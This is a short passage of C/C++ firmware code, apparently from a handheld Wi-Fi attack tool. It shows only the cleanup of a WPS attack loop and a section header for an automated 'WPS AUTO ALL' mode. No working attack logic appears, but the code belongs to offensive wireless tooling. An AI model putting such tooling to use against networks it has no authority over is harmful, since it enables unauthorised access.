        if (check(EscPress)) wps_attack_running = false;
        vTaskDelay(pdMS_TO_TICKS(5));
    }

    wpsDeinitInjectionMode();
    returnToMenu = true;
}

//================================================================================
// 9. WPS AUTO ALL
//================================================================================
